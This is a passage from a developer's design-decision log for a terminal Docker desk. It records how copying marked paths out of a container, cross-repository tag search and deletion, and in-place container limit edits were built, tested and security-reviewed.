Each fix was then checked the way the first version's guards were: the guard removed, and the
test seen to fail. Twelve guards in all, each caught.

Not verified by the review, and still so: that no library message reaches a *job record* is
held for the report and its notes; no test reads the job's text for it. The job says the
desk's own words about the read, and a layer's reason reaches it only through the report.

### ZS10 — Round thirty-one: what was run

See docs/TESTING.md, round thirty-one. No real daemon was read or asked anything in this
round. The suites were run with `TMPDIR=/tmp`: the session's own temporary directory is 108
characters long, which is the limit of a unix socket's path, so every test that starts the
fake daemon fails there with `bind: invalid argument`, before and after the change; four tests
also assume the default directory. With it, the untouched tree and the changed tree both pass.

## Round thirty-two — copying marked paths out

OpenSpec change [`copy-marked-paths`](../openspec/changes/copy-marked-paths/) (no new
capability; `container-file-copy`, `files-explorer` and `mutation-safety` modified). The
instruction for the round: apply the change as written, working autonomously — "where you would
ask, decide and record" — and test and validate it as QA and as a security engineer would;
vulnerable code is not accepted. The change's design D1–D11 is implemented as MK1–MK11 below;
MK12 onward are what had to be decided or was found while building it. W3 and W5 (round
seventeen) stand unchanged for a copy of one path.

The gap it closes: copy out took one path a job and refused an existing destination, so a log
directory with its sibling logs and the configuration that writes them was three forms, three
destinations and a merge by hand.

### MK1 — Marks are an ordered set of paths, held by the Files view

**Decided:** `markSet` in `internal/ui/files.go` is a slice in mark order and a map for
membership. It is not in `files.View`, which stays a pure derivation of the index, the filter
and the order. A mark whose path `Index.Lookup` no longer finds is swept where the view is
derived, when the tree is a new one; closing the view and opening it on another object clear the
set. **Alternative:** a `marked` field on `files.Row` — the row is made again by every filter,
order and refresh, so the mark would be copied into every derivation. **Cost:** the sweep is
one lookup per mark per new tree, and it runs at the next drawing, not when the change list
arrives (MK23).

### MK2 — `Space` marks on a container; a page is `PgUp` `PgDn` `Ctrl+F` `Ctrl+B`

**Decided:** on a container `Space` toggles the highlighted path and leaves the cursor where it
is, as it selects in the List pane. On an image it still pages and marks nothing: a mark exists
to be copied out, and an image cannot be copied from. **Alternative:** a new key (`m`) — two
selection conventions in one desk. **Cost:** `Space` no longer pages in a container's Files
view; the footer, the help and the README say so, and the other page keys are unchanged.

### MK3 — Any mark means the folder form; no mark means the path form

**Decided:** `o` reads the mark set when it is pressed. No marks: round seventeen's form and
job, untouched. One mark or more: the set form, whose one field is a new folder. A single mark
is a set. **Alternative:** one mark copies to an exact path — the same key would change its
destination rule by count. **Cost:** to copy one path to an exact name the operator unmarks
first; the form's title and its "New local folder" field say which rule is in force.

### MK4 — One new folder, each source under its own last name; collisions and nesting refused

**Decided:** a source lands at `folder/base(source)`, the name the daemon's archive already
gives its top-level entry. The folder must not exist and its parent must; the job creates it.
Two sources with one base, and a source inside another, are refused before anything is sent,
with both paths named (`copySetConflict`). **Alternatives:** renaming a collision with a suffix,
or laying sources out by their full path (`folder/var/log/nginx`) — the operator could not
predict the result, and a full-path layout collides with a source literally named `var`;
merging into an existing folder — the copy could not remove the folder when nothing was kept,
and would replace files it did not create. **Cost:** two `nginx` directories take two passes.

### MK5 — One archive `GET` per source, extracted by the existing `transfer.Extract`

**Decided:** the job walks the marks in order; for each it calls `CopyFromContainer`, checks
that the stat names the base it asked for, and calls `Extract` at `folder/base`. Sequential.
`internal/transfer` is unchanged. **Alternatives:** one request with several paths — the
Engine API takes one `path`; a multi-top-level extractor — it would relax the tested
one-entry rule and need link tracking across archives. **Cost:** N requests, one after
another; a hostile daemon gets N chances to answer badly, each held to one source's place.

### MK6 — A failed source removes only its own tree, and the loop goes on

**Decided:** each source is its own `Extract` at its own destination, so `Extract`'s clean-up
is per-source. The job logs `failed <source>: <reason>` and continues. With at least one source
kept it returns nil — a success with a failure in its output; with none it removes the folder
(`os.Remove`: an empty folder only) and returns the first failure. **Alternative:** stop at the
first failure — for a set of logs the sources already copied are the point. **Cost:** a job
shown as succeeded can hold a failed source; the status and the last lines say `1 failed`.

### MK7 — A cancel stops the source in flight and keeps the finished ones

**Decided:** the in-flight request or extraction ends with the context, its tree is removed,
no other source is started, and the job returns the context's error, so it is shown Cancelled.
Finished sources stay; with none finished, the folder goes too. **This is the one deliberate
difference from W5**, where a cancel of one path leaves nothing; that job is unchanged.
**Alternative:** remove everything — discarding finished work makes the operator avoid the
only stop control on a long copy. **Cost:** "cancelled" does not mean "nothing on disk" for a
set; the form says so before Enter and the job lists what was kept.

### MK8 — Deleted paths are left out when the form opens; a path gone later fails alone

**Decided:** a mark whose node is deleted, or that lies beneath a deleted directory, is listed
under "Left out" with its reason, not counted and never requested. With every mark left out
Enter starts nothing. A path that vanishes between the form and its request is the daemon's 404
and one failed source (MK6); the form does not read the change list again to narrow that gap.
**Cost:** the gap exists, and is the reason MK6 does not stop the set.

### MK9 — The job names the count, each source and the totals; a set has no fraction

**Decided:** title `copy out of 3 paths`, target `<container>: 3 paths`; one line per source —
`copied <source> to <dest> — bytes, entries`, or `failed`/`cancelled`/`not started`/`left out`
with the reason — then `kept K of N sources in <folder>` with the totals. The status is
`source 2 of 5 · wrote … · … entries`. No fraction: a directory's stat has no tree size.
**Alternative:** a HEAD per source first — twice the requests for a bar that still knows
nothing of a directory. **Cost:** no percentage on a long set.

### MK10 — The set form is `formCopyOut` with a window on its mapping

**Decided:** `copyForm` gained `set`, `sources`, `left` and the window's offset. The form keeps
the container, the daemon, the count, the folder field and the resolved folder on top, the
refusal and the keys at the bottom, and windows the mapping, the left-out list and the rules
between them; `PgUp`/`PgDn` move the window and are never typed into the field. The two type
notes — a symlink is copied as a link; a directory is read from the container's filesystem as
it is now — are drawn under the source they are about. **Alternative:** a `formCopySet` kind —
a second form lifecycle for one field. **Cost:** `copyBody` takes the dialog's height.

### MK11 — The folder is made `0755` by the job, and only by the job

**Decided:** `os.Mkdir(folder, 0o755)` — less the umask — in the job, after the form's
`checkCopyOutDest`. A folder that appeared in between makes the job fail before any request,
and what is there is not touched (`TestCopySetFolderAppearsBeforeTheJob`). **Considered:**
`0700`, so that what a set copies is the operator's alone whatever modes the container's files
have. Kept as designed: a single copy of a directory already takes the container's mode, files
keep theirs under either rule, and the folder is where the operator names it. **Cost, for the
owner:** on a shared machine with a permissive umask, a set copied under a world-readable
parent is as readable as its files' own modes allow — as with `docker cp`.

### MK12 — Decided: the mark is the List pane's `✓`, in the gutter's second cell

The row's gutter was two cells, `▸` and a space. The mark takes the space: `▸✓` on the
highlighted row, ` ✓` elsewhere, as the List draws a selection. No column moves, so a view
without marks is drawn exactly as before. The count is on the line above the list
(`3 marked`), counted from the set, not the rows: a mark the filter hides counts.

### MK13 — Decided: `Space mark` is in the footer where it is seen, and four captures change

The footer is cut on the right. Without marks `Space mark` stands before `o copy out`; with
marks `Space mark  o copy 3 marked out` moves to the front, since what `o` will copy is the
pair that must not be cut. **This departs from task 4.5's letter** ("the screen diff holds only
the new files"): the footers of `49`, `50`, `56` and `57` — captures of a container's Files
view — now hold `Space mark`, which task 1.4 asks for. They were regenerated; every other
existing capture was put back as it was. Hiding the hint to keep four files byte-identical
would have documented a footer the desk no longer draws. **Cost:** the footer is twelve cells
fuller: at 120 columns `i copy in` is now the pair cut on the right where it was shown before.
The help lists every key.

### MK14 — Decided: the marks outlive the job

The spec clears the marks on close and on another container, and nowhere else. The List pane
clears its selection when a job starts; here a started set keeps its marks, so a second folder
(a set after a failed source, say) is one key away, and the job holds its own copy of the
paths. **Cost:** `o` again offers the same set; the same folder is refused, since it exists now.

### MK15 — Decided: a deleted row can be marked, the root cannot

Marking does not read the row's change: a mark can be set before the container deletes its
path, so the form must leave deleted marks out anyway (MK8), and one rule is simpler than two.
The root is not a row; `onFilesMarkKey` refuses it all the same, as `o` does.

### MK16 — Decided: "deleted" is read from the index, not from the view's row

The design checks a mark "against the view row". A marked path the filter hides, or in a closed
directory, has no row. The form asks the index instead: the node's own change, then every
ancestor's. It is the same fact the row's `Gone` draws.

### MK17 — Decided: an ambiguous set is said when the form opens

The spec refuses "before sending anything". Waiting for Enter would have the operator name a
folder for a set that cannot be copied. The conflict is drawn in the form's pinned lines from
the first frame, and Enter repeats it; nothing is sent either way.

### MK18 — Decided: the name is gated twice, and the gate lives beside the job

`copySourceRefusal` (in the form) refuses a path that is not absolute, not clean, the root, or
whose last element cannot be one plain file name here. `copySetDest` (in the job) refuses again
and checks that `filepath.Join(folder, base)` is directly inside the folder. The tree's paths
are clean already — this does not depend on it. The design allowed "at most one helper" in
`internal/files`; none was needed: the checks are about this machine's names, and stay in
`internal/ui/copyset.go` with the job they guard.

### MK19 — Decided: the set's code is `copyset.go`, not more of `copy.go`

The proposal names `copy.go`. The set's form, refusals and job are 400 lines with their own
header of rules; `copy.go` keeps the path form and gained only the dispatch.

### MK20 — Found and decided: "removed what it wrote" is said only when it is so

`Extract` reports how many paths it tried to remove, and says in its error when it could not
remove them all. The set job says "left nothing" in its summary, so it looks: if a failed
source's destination is still there after a clean-up that had something to remove, the line
names it as left, incomplete, and the summary says so instead. When nothing was kept, the
folder is removed with `os.Remove`, which fails on a folder that still holds anything — a
file someone else put there included — and the job then says the folder was left.

### MK21 — Decided: Cancelled only when the cancel stopped something

A cancel that arrives after the last source finished changes nothing: the job returns nil and
is shown succeeded. The job returns the context's error only when a source was in flight or
not yet started when the context ended.

### MK22 — Found: a path the change list alone names has no type

Before the image is read, a changed or added path is of unknown type, so neither note of the
spec can be chosen. Such a source says that its type is known when the daemon answers, and
that a directory is copied with everything it holds then.

### MK23 — Found: the sweep runs at the next drawing

Marks are swept where the view is derived (MK1), which is the next frame or key after a new
change list — not the message that delivers it. Every reader of the set derives the view
first (the footer, the count, `o`), so no stale mark is drawn, counted or copied.

### MK24 — Decided: names that differ only in case are left to the second gate

On a filesystem that ignores case `Makefile` and `makefile` cannot both be written. Refusing
them in the form would refuse a legitimate set on every other filesystem. The second source
fails at `Extract`'s `O_EXCL`/`Mkdir` — "already exists: nothing is replaced" — and the first
is kept (`TestCopySetSecondGateRefusesAnExistingName`). The README's limits say so.

### MK25 — Found: `Esc` then a key within milliseconds is Alt+key, and a session lost its filter

The full suite failed once in `e2e.TestCopyIn`, a session this round did not write: "a refused
copy out read the archive 1 times". The session sends `Esc`, then `/` 15 ms later; under load
the terminal layer reads the pair as Alt+`/`, the filter never opens, and the letters of
`nginx.conf` reach the tree as keys — `o` opens the copy form, `n` `f` name a folder `nf`, and
Enter copies into the test's own directory. It is the test's timing, not the desk's rule: a
person's `Esc` and next key are far apart. **Decided:** the copy sessions, old and new, press
`Esc` through `escThen`, which waits 120 ms before the next key. Eight runs in a row of the
four copy sessions then passed. Other sessions that send `Esc` and a key together were left as
they are; `make e2e` under load still times out in some of them (MK27).

### MK26 — An independent review, before calling it done

As ZS9 did, the change was read by a separate pass that was given the code, the tests and the
spec — not this record — and asked to break, with a demonstration: a write outside the new
folder, one source writing over or through another, a request before Enter or one that is not
a `GET`, a control character reaching the terminal, contents in a job, a statement of the job
that the disk contradicts, a stale mark, a panic or a leak, and tests that pass with the
feature broken. **It could not break containment, the requests, the contents rule or the
marks**: climbing and absolute names, a second top-level entry aimed at a kept source, hard
links through a symlink an earlier source left, entries beneath a symlink, hostile bases, and a
folder that holds something were each refused with nothing written outside. What it found, and
what was done:

| # | Finding | What was done |
| --- | --- | --- |
| 1 | Medium: a local error raised on an archive entry (a write that fails with `EFBIG`, `ENOSPC`; a clean-up that cannot remove) carries that entry's raw name inside the extractor's sentence, and reached the job's output and error with its escape sequences; the job dialog's own backstop dropped some and let colour through | `copyErrText` makes every control, invalid and reordering character visible in whatever the error says, without escaping twice (`copyVisible`); `TestCopyErrTextEscapesWrappedLocalErrors`, `TestCopySetJobEscapesALocalWriteError`. The single-path job had the same hole since round seventeen and now returns the same text; `TestCopyOutJobEscapesALocalError` |
| 2 | Low: a source the daemon refused while a cancel arrived was called cancelled, and the daemon's reason was lost | cancelled only when the error is the context's own; otherwise a failed source with its reason (MK21 holds); `TestCopySetFailureDuringACancelKeepsItsReason` |
| 3 | Low: a partial file the job could not `Lstat` was called removed | a leftover unless the path is known not to exist; `TestCopySetLeftoverItCannotSee` |
| 4 | Low: a cancelled set that kept nothing ended on the status `wrote 4.1kB` | the last status says nothing of the copy is on this machine; `TestCopySetStatusWhenNothingIsKept` |
| 5 | Low: 600 skipped devices under one marked directory pushed the earlier sources' results out of the job's 500 lines | twenty skipped entries a source are named and the rest counted; the totals hold a count, not the names; `TestCopySetBoundsSkippedLines` |
| 6 | Low: a refusal naming two 1,500-character paths made the form taller than the terminal, its keys off screen | a refusal cuts a long path in its middle (the mapping shows it whole), and takes four lines at most; `TestCopySetLongConflictKeepsTheKeys` |
| 7 | Tests: seven guards could be removed with every test passing — the escaping of the form's paths, destinations and left-out list, of the container's name in the status, target and output, the path-error branch, and the archive body's `Close` | `TestCopySetFormEscapesNames` draws the form, its scrolled pages, the status line and the job with a hostile path and container name; `TestCopySetClosesEveryArchive` |

Each fix was then checked as the reviewer's were: the guard removed, and the tests run.
Thirteen guards; eleven caught. The two that were not: the escaping of the folder in the status
line — the folder is what the operator typed, and no test types a control character — and the
path-error branch of `copyErrText`, which the new backstop made redundant; it was deleted.

Not verified by the review, and still so: what a saved job output (`W`) holds for a job from
before this fix is not a question any more, but no test saves a set job's output to a file; and
a filesystem that ignores case was reasoned about (MK24), not run.

## Round thirty-three — searching a tag across repositories, and deleting one

OpenSpec change [`search-and-delete-registry-tags`](../openspec/changes/search-and-delete-registry-tags/)
(two new capabilities, `registry-tag-search` and `registry-tag-delete`; `repository-browser`
modified). The instruction for the round: apply the change as written, working autonomously —
"where you would ask, decide and record" — and test and validate it as QA and as a security
engineer would; vulnerable code is not accepted. The change's design D1–D12 is implemented as
RD1–RD12 below; RD13 onward are what had to be decided or was found while building it.

The gap it closes: the desk browsed one repository's tags and sent a registry nothing but
reads. Removing an old tag meant leaving the desk, and a tag name such as `latest` exists in
many repositories at once — a find-and-delete that forgets the repository acts on the wrong
object. **This is the first request in the desk that changes a registry.** U12 (round eleven:
"the desk sends GETs only" to a registry) now has one exception, named in RD7.

### RD1 — Two capabilities; the browser keeps its behaviour

**Decided:** the search is `internal/ui/tagsearch.go` with its own state (`Model.ts`) and its
own `repository.Browser`; the delete is `internal/plan/remotedelete.go`. The repository browser
(`B`) gained one key — `L`, which opens the search over it — and no request. **Alternative:**
a multi-repository mode of the browser — rejected by the design: its one-repository premise is
what makes its join and cache simple.

### RD2 — The set is built, never discovered first

**Decided:** `repository.BuildSet(browsed, images, added)`: the repository the browser holds,
the repositories of the local images (their `RepoTags` and `RepoDigests`), and the names the
operator added, in that order, each through `registry.ParseRepository` and kept once by its
canonical name — `acme/api` and `docker.io/acme/api:1` are one repository. An operator's name
that does not parse is reported and not asked; a daemon's (`<none>:<none>`) is passed over
without a word, since it is not the operator's mistake.

### RD3 — `_catalog` is asked only when the operator asks, and never of the two vendors

**Decided:** `registry.Client.ListCatalog` sends `GET /v2/_catalog?n=100` with the scope
`registry:catalog:*`, follows a `Link` only when `sameListing` accepts it for `/v2/_catalog`
on the same host and scheme, keeps at most 100 names of one answer, and drops every name that
is not a repository path by the reference grammar (counted, never drawn). `registry.VendorOf`
refuses Docker Hub and GHCR by name before a credential is read: it looks at the reference's
domain, the host requests go to *and* the configuration key, because Docker Hub is `docker.io`
in a reference, `registry-1.docker.io` on the wire and `https://index.docker.io/v1/` in the
configuration; a port or a trailing dot does not make a vendor another host. A 401 (and a 403,
and a refused token) is `registry.CatalogNotAllowed` — "this registry does not allow listing its
repositories" — and never a sentence about what the registry holds. See RD16 for the bound.

### RD4 — The search is one job, shaped like the build-time batch

**Decided:** `repository.Browser.Search`: one credential resolution and one
`tags/list?n=100` request a repository, an exact match, no manifest; a progress callback; a
stop before the next request on cancellation; a stop on `registry.KindQuota` that keeps what
was read; 200 repositories at most (`SearchBudget`), with the rest counted. A 401, a 404 or
any other failure is that repository's answer and the search goes on. `--no-registry` and a
tag outside the grammar are refused before any request.

### RD5 — A result is `repository:tag`

**Decided:** rows are keyed by `repository.Key(repo, tag)` and drawn as
`repository.Hit.Reference()`. `Hit.Join` is `JoinLocal` for the row's own repository, so a
local image of `acme/web` that records a digest does not make `acme/base:latest` say `here`
when `acme/base` holds the very same manifest — the fixture has exactly that (RD11).

### RD6 — Delete targets the digest; the sibling check is bounded and says what it skipped

**Decided:** `repository.Browser.Siblings`: one `tags/list?n=100` page; tags described this
session are compared at no request (RD24 bounds how old such an answer may be); then one
`HEAD /v2/<path>/manifests/<tag>` for each remaining tag in text order until 25 requests are
spent (`SiblingBudget`). It returns the siblings and an account — listed, compared from kept
answers, asked, not checked, and whether the registry lists more than the page. The
confirmation says "is the only tag on that digest" only when every other tag was compared
(`Siblings.Complete`), and otherwise says how many were not.

### RD7 — The delete is one request, with its own scope; the three scopes

**Decided:** the request helper takes the scope from its caller (`registry.call`), so each
request names what it needs:

| Request | Scope |
| --- | --- |
| every read of a repository — `tags/list`, a manifest `GET` or `HEAD`, a config blob | `repository:<path>:pull` |
| `GET /v2/_catalog` | `registry:catalog:*` |
| `DELETE /v2/<path>/manifests/<digest>` | `repository:<path>:pull,delete` |

The token cache key already holds the scope, so the three never share a token: a pull token is
not presented for a DELETE (`TestDeleteScopeIsNotThePullToken`). The package comment that said
"sends GET requests only" now names the exception.

**The delete's status mapping** (`registry.Client.DeleteManifest`), each with one sentence:

| Answer | Kind | What is said |
| --- | --- | --- |
| `202` | none (success) | the registry accepted the removal — RD9 |
| `401` after the challenge, or a refused token | `KindUnauthorized`, `KindTokenRefused` | `DeleteCredentialLimit`: "this credential cannot delete from this repository" |
| `403` | `KindDenied` | the same sentence |
| `404` | `KindNotFound` | "the registry has no such manifest in `<path>`"; nothing was deleted |
| `405` | `KindUnsupported` (new) | `DeleteUnsupported`: "this registry does not allow manifest deletion" — and that it says nothing about the tag |
| `429` | `KindQuota` | the quota sentence, with its reset |
| any other, `200` and `204` included | `KindUnreadable` | "not 202 Accepted; whether the manifest was removed is not known" (RD20) |

### RD8 — Docker Hub and GHCR are refused by name, before sending

**Decided:** `registry.DeleteRefusal` is asked in four places — the view (before a
confirmation), `plan.RemoteDelete`, `repository.Browser.DeleteTag` and
`registry.Client.DeleteManifest` — so no path reaches a request. The sentences are
`DeleteRefusedDockerHub` and `DeleteRefusedGHCR`, each naming the vendor path the desk does
not call. **Trade, from the design:** a vendor that starts accepting protocol deletion is
still refused until the desk is changed; a wrong deletion is worse than a missed one.

### RD9 — `202 Accepted` is said as acceptance

**Decided:** the job says the registry accepted the removal of the manifest, names the tags
that no longer resolve, and says layers remain until the registry collects garbage
(`plan.RemoteDeleteAccepted`). No sentence of the plan or the job uses a word for space; the
tests hold both against a list (`freed`, `reclaim`, `space`, …). On success the search drops
its kept descriptions of every tag of that repository on that digest, the row leaves the
results, the browser's kept answers for those tags are dropped too, and nothing is listed
again — `r` in the browser stays the one explicit refresh.

### RD10 — The word is the full `repository:tag`

**Decided:** `Plan.Word` is `Repo.Repository() + ":" + tag`, the row as it is drawn, at
`plan.TierTyped`. A mismatch says the text does not match the full reference. The dialog shows
the manifest's digest in full where every other plan shows the daemon — a remote delete sends a
daemon nothing — then the registry host and the credential's source.

### RD11 — The fake registry: a catalogue, an optional delete, and scopes

**Decided:** `_catalog` with `n`/`last` and `Link`; `SetDeleteAllowed` — off, a manifest
`DELETE` answers `405 {"errors":[{"code":"UNSUPPORTED"}]}`; on, the manifest and every tag of
that repository on it go, `202`. Beyond the design: the fake now records the scope each token
was granted and requires `delete` for a DELETE and `registry:catalog:*` for the catalogue
(`SetDeleteGranted(false)` grants less than was asked, as a token service does), and
`SetRealmOnRegistryHost` puts the token service on the registry's own host — without these the
scope and the RD19 rule could not be tested. `fakeengine.SeedSearch` adds `acme/web` and
`acme/base`: `latest` in three repositories, `latest` and `stable` on one digest in
`acme/web`, and that same manifest as `acme/base:latest`.

### RD12 — Keys

**Decided:** `L` from any pane, and from the repository browser. In the view: `e` the tag
line, `a` add a repository, `D` discover, `Tab` the next catalogue page, `/` filter, `Enter`
ask what the highlighted result names, `r` search again, `c` cancel, `x` clear what was added,
`d` delete, `Esc` out of a line, then the filter, then the view. `e`, `a`, `D`, `x`, `r`, `c`
and `Enter` are not in the design's list; a view with three typed lines needs a way into each.

### RD13 — Decided: `L` sends nothing; Enter on the tag line starts the search

The design says `L` "opens search". The browser asks at once on `B`, which is one request. A
search is up to 200, to every registry a local image names. **Decided:** the view opens with
the tag line filled from the highlighted row and in edit; nothing is asked until Enter.

### RD14 — Decided: results arriving place a highlight that asks nothing

The spec: no manifest request "until a row is highlighted", and a scenario where the search
has answered "and no result row is highlighted". The view always draws a cursor. **Decided:**
a highlight placed by results arriving, or by the pointer, is *quiet* — it is not described.
A movement key, or `Enter`, makes the highlight the keyboard's, and the row it rests on is
then described once.

### RD15 — Found: one request a repository cannot answer for a long repository

A `tags/list` page is 100 names in the registry's own order. A repository with more, whose
first page does not show the tag, may or may not have it. The spec fixes one request a
repository and forbids a manifest request, so the exact answer (a `HEAD` on the tag) is not
available to the search. **Decided:** such a repository is its own answer — "not known: it is
not among the first 100 tags, and the registry lists more" — never "does not list it".
**Cost:** `latest` in a repository of several hundred version tags is reported as not known;
`B` on that repository answers it. This is for the owner to weigh: allowing one manifest
`HEAD` a repository instead would make the search exact at the same request count.

### RD16 — Decided: one catalogue page a request, three a discovery, names onto the list

The spec says the desk "SHALL hold at most one bounded page"; the design says "at most three
pages". **Decided, satisfying both:** one request reads one page of at most 100 names; its
valid names go onto the operator's list (the search set), which holds 500 at most and says
when a name did not fit; the view keeps only the cursor of the next page; `Tab` reads it; and
after three pages of one discovery no further page is asked for. Nothing is asked of a
repository by discovery — the names wait for a search.

### RD17 — Decided: "a selection" is the desk's

The search view has no multi-select, so "several rows are selected" can only be the List
pane's selection behind it. **Decided:** `d` passes that selection to `invokeOn`, which
refuses a one-object action while any selection stands — "works on one object at a time".
One confirmation deletes one tag, whatever is selected elsewhere.

### RD18 — Decided: a browsed row is deleted through the search

The proposal says "a result or a browsed row"; the tasks wire `d` on a result, and `d` in the
browser is the build times. **Decided:** `L` in the browser opens the search over it with the
browsed repository first in the set and the highlighted tag on the line; Enter, then `d`.
No second delete key, and no second path to the request.

### RD19 — Decided: the delete is stricter than a read about where it may go

A read answers a Bearer challenge by asking the realm the registry names, which is usually
another host (`auth.docker.io`), with the registry's credential — that is how the protocol
works, and it stays so. The spec for delete: "when a registry or token service names a host
other than the registry's own, the credential is not sent there and the delete fails with a
reason". **Decided:** for the DELETE (`call.strict`) (a) no redirect is followed at all — a
`307` or `308` would re-send the DELETE, and the token, to the new place; (b) a token realm
whose host, scheme or user-info is not the registry's own is refused when there is a credential
to send. An anonymous delete may still fetch an anonymous token anywhere: nothing of the
operator's travels. **Cost, for the owner to weigh:** a self-hosted registry whose token
service lives on another host (GitLab's `/jwt/auth` on the GitLab host, a separate Harbor
core) cannot be deleted from with a credential; the job says why.

### RD20 — Decided: only `202` is success

Some registries answer a manifest `DELETE` with `200` or `204`. The spec names `202`.
**Decided:** anything else is not called success *or* failure: "the registry answered 200 to
the delete, not 202 Accepted; whether the manifest was removed is not known". The row stays;
a new search says.

### RD21 — Decided: a reference is checked against its own name where it is used

`registry.Ref` carries the host a request goes to and the key its credential is filed under
as separate fields. A `Ref` built by hand could pair one registry's host with another's key,
and the delete would then send that other registry's credential. **Decided:**
`plan.checkRemoteRef` requires `registry.ParseRepository(r.Name) == r`, in the constructor and
again in `checkRemoteDeletePlan` where the request is made, with the digest
(`^sha256:[0-9a-f]{64}$`), the tag and the path (the reference grammar) checked beside it. The
client checks the digest and the path once more: a DELETE can never name a tag.

### RD22 — Decided: the delete is bound to the credential's source, as a push is

**Decided:** the confirmation names where the credential came from; the job resolves it
again and sends nothing if the source is now another — the operator agreed to that source
(P-round's rule for a push, kept).

### RD23 — Decided: the confirmation is built from reads the operator can drop

`d` resolves the credential, describes the tag if it was not described, and runs the sibling
check — up to 27 requests — before a dialog exists. **Decided:** it is the desk's usual
"preparing" state: any key drops it, the dialog then never appears, and the requests are
cancelled at the next frame. The whole of it is bounded at 90 s.

### RD24 — Decided: a kept description older than ten minutes is asked again

The design compares "tags whose description is already kept at no cost". A tag described an
hour ago may have moved onto the digest about to be deleted; a stale "another digest" would
hide a sibling. **Decided:** only descriptions read within `siblingFresh` (10 minutes) are
compared for free; older ones are asked with a `HEAD`, inside the budget. The confirmation
says how many came from kept answers and how many were asked.

### RD25 — Decided: a row that names a vendor says so even when it is not a result

`d` on a row that gave no result says there is nothing to delete. For a row that names
`docker.io` or `ghcr.io` it says the vendor's sentence instead, and the detail pane shows it
before `d` is pressed: the spec's "when the row names `ghcr.io`" does not depend on what the
search found there.

### RD26 — Decided: the sandbox's registry allows deletion; the fake's default does not

`fake-dockerd -registry` now seeds `SeedSearch` and switches deletion on, so `make sandbox`
can try the whole path where nothing is real. `fakeregistry.New` and `Listen` keep the default
off, as Distribution does.

### RD27 — Found: the end-to-end binary has no test guard

`internal/e2e` runs the real binary, which is not under `testguard`. A search asks the
registry of every local image, so a fixture with a `ghcr.io` image would send a packet to
`ghcr.io` from a test. **Decided:** those sessions run with `HTTPS_PROXY` pointing at a closed
loopback port, so every HTTPS request fails at once on this machine, and the fake registry —
plain HTTP on loopback — is still reached directly. The `ghcr.io` row of the session is
therefore a row that gave no list, and is refused through RD25.

### RD28 — Not done, on purpose

No vendor API and no vendor token. No batch delete, no delete of every tag, no remote prune,
no garbage collection. No configuration file: the operator's list is the session's (it
survives a change of focused daemon, and nothing else). No delete key in the repository
browser (RD18). No pointer action deletes: a click moves the highlight and asks nothing.

## Round thirty-four — editing a container's limits in place

The brief was the OpenSpec change `edit-container-limits`: `E` on Containers changes a
container's memory, swap, reservation, CPU count, shares, cpuset, process limit and restart
policy through one `POST /containers/{id}/update`, so that a limit can be raised without a
restart, a new ID or an empty log. It was applied without the owner in the loop ("where you
would ask, decide and record"), with the instruction to test and validate it as QA and
security would, and that vulnerable code is not acceptable. EL1–EL10 restate the design's
D1–D10 against the code, with what the code or a real daemon contradicted; EL11–EL18 are what
was decided where the plan left room; EL19 is the review; EL20 what was run; EL21 what it does
not do.

The real-daemon facts below were read on this machine's Docker 29.10.0 with **scratch
containers only** — created from the local `hello-world` image, never started, removed again —
and `curl` to the same daemon for the status codes. No existing container, image, volume or
network was touched, and no update was sent to anything but those scratch containers.

### EL1 — The edit reads the inspect document, not the re-create model (D1)

Contradicted in a detail: `ContainerDetail` does not carry `HostConfig`, it carries the
daemon's whole document as `Raw`. `plan.ReadLimits` decodes the narrow `HostConfig` part of it
with the re-create's own `rawHost` and `decodeDoc` (whose error never quotes the document) and
refuses nothing: a privileged container with a fixed address is as editable as any other.

### EL2 — One step, absolute values, one request (D2)

`plan.UpdateContainer` builds one `OpUpdateContainer` step, `TierConfirm`, whose payload is the
values the form showed (`Shown`) and the exact request (`engine.UpdateSpec`). Nothing is sent
at build time (tested: no mutating request). `Execute` dispatches the step to `executeUpdate`.

### EL3 — Empty means leave; `0` is refused where it would mean leave (D3)

An empty field is not in the request. **Decided:** typing `0` into memory, swap, the
reservation, the CPU count or shares is refused with the reason ("0 would leave the value as
it is: an update cannot remove …"), because sending it would silently do nothing. The process
limit takes `0` or `-1` and sends `-1`; removing a limit that is not there is not a change.
**Verified:** the daemon stores a removed process limit as `0` (and accepts `-5` the same way;
the form refuses anything below `-1`).

### EL4 — Memory and swap are a pair; `-1` is sent again (D4)

**Found on the real daemon, contradicting a reading of the spec:** memory above the *stored*
swap is refused (409, "Memory limit should be smaller than already set memoryswap limit,
update the memoryswap at the same time") unless swap is in the request — **also when the
stored swap is `-1`**: the daemon compares the numbers, and every memory value is above `-1`.
The spec's scenario "the swap field holds `-1` and the operator raises memory to 8 GiB → the
edit is accepted" is therefore only true if the `-1` travels with the memory. **Decided:** when
memory goes above the stored swap and the swap field still holds that value, the request carries
it (`UpdateSpec.SwapCarried`); it is not listed as a change, and the confirmation says why it is
sent. Memory on a container with no swap at all (an unlimited one) asks for swap in the form.
Swap without any memory limit is refused (the daemon's "set the Memory limit when using
Memoryswap").

### EL5 — The CPU mode is the container's (D5)

Followed as written: a container with a quota or period has no CPU count field, and the form
shows the quota and period and why. **Decided:** the quota and period parsers task 2.1 asks
for exist and `ParseUpdate` applies the mode rule to them (a quota on a count or unlimited
container is refused; on a quota container it is accepted), but the form does not offer them in
this cut — D5's consequence and the README's limitation stand. A later change only has to add
the two fields. **Verified:** both conflicts are the daemon's (409 "Nano CPUs cannot be updated
as CPU Period has already been set", and the reverse).

### EL6 — Units are the daemon's (D6)

`b`, `k`, `m`, `g` (binary, an `ib`/`b` after them allowed), fractions truncated to bytes as the
CLI truncates them, at most 19 digits and 9 decimals, bounded at 2^60 so no product overflows.
The CPU count: digits (`.5` as the CLI takes it), at most three decimals, at most six integer
digits, and at least 0.01 (EL19). The pre-fill uses the
largest exact unit, so `1536m` rather than a rounded `1.5g`, and the text parses back to the
same number. **Found by a test:** a value another client set at full precision (1.23456789 CPUs)
would be read back and refused (three decimals) though the operator never touched it.
**Decided:** a field whose text is its pre-filled text is not parsed at all; the restart field
likewise (EL15).

### EL7 — The re-read guard, twice (D7)

The container is read again when Enter builds the confirmation — a changed value is a blocker
naming it, and the dialog cannot be confirmed — and once more in the job, immediately before the
request: a changed value fails the job with "changed since the form was read: memory was
512 MiB, is now 768 MiB; nothing was sent". The comparison covers exactly the values the form
shows (a label changed meanwhile does not block, tested). A container removed meanwhile: the
form says so and is not submitted, or the job says "the container is gone … nothing was sent".

### EL8 — The confirmation (D8)

The desk's own plan dialog: target and short ID, the daemon line, each change as `old -> new`,
the timing — "Applied now" for running and paused, "Stored … at its next start; it stays
exited" otherwise, and for `restarting` "applies when it next starts" (the daemon applies
resources to a running task only when it is not restarting) — the lowered-memory warning (also when
